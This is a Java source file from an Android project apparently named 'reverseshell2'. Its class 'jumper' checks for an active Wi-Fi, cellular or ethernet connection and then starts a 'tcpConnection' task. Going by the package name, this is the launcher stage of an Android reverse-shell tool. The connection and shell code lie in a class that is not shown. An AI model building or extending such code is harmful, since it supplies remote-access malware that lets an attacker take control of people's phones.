package com.example.reverseshell2;

import android.content.Context;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.os.Handler;
import android.os.Looper;

public class jumper {

    private final Context context;
    private final Handler ui = new Handler(Looper.getMainLooper());

    public jumper(Context context) {
        this.context = context;
    }

    public void init() {
        if (!isConnected()) {
            return;
        }
        ui.post(() -> new tcpConnection(context).start());
    }

    private boolean isConnected() {
        ConnectivityManager cm = (ConnectivityManager) context.getSystemService(Context.CONNECTIVITY_SERVICE);
        if (cm == null) {
            return false;
        }
        Network network = cm.getActiveNetwork();
        if (network == null) {
            return false;
        }
        NetworkCapabilities caps = cm.getNetworkCapabilities(network);
        return caps != null && (caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)
                || caps.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR)
                || caps.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET));
    }
}
